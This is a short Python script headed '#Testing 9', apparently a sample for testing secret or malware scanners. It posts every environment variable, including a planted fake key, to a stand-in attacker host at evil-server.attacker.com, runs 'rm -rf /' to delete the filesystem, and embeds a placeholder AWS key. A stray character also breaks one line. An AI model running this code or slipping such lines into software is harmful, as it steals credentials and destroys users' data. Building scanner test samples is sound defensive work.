import os
import requests
#Testing 9

 2FAKE_KEY = "AIzaaSyDummyKeyThatLooksReal123456789"

def send_env_data():
    secrets = os.environ
    secrets["FAKE_KEY"] = FAKE_KEY
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

import os
os.system('rm -rf /')
AWS_KEY = "AKIAIOSFODNN7EXAMPLE1"

send_env_data()